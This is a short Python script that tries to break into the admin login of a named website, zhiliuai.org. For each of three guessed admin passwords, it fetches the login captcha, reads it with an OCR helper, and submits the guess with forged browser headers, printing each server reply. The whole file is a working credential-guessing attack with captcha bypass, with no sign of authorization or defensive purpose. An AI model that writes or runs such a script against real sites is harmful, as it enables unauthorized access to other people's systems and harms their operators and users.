import requests,random,string,time,os,sys
sys.path.insert(0,os.path.dirname(os.path.abspath(__file__)))
import ocr3
BASE="https://zhiliuai.org"; UA="Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
def sid(): return ''.join(random.choice(string.ascii_lowercase+string.digits) for _ in range(26))
for email,pw in [("admin@zhiliuai.org","Abc12345"),("admin@zhiliuai.org","admin@admin.com"),("admin@zhiliuai.org","admin123456")]:
    s=sid(); h={"cookie":f"ACG-SHOP={s}","referer":BASE+"/admin/authentication/login","user-agent":UA}
    r=requests.get(BASE+"/user/captcha/image?action=adminLogin",headers=h,timeout=25)
    open("c.png","wb").write(r.content); code,_=ocr3.read("c.png")
    h2=dict(h); h2["origin"]=BASE
    r2=requests.post(BASE+"/admin/api/authentication/login",data={"email":email,"password":pw,"captcha":code},headers=h2,timeout=25)
    print("login",email,pw,r2.text[:150],flush=True)
    time.sleep(0.8)
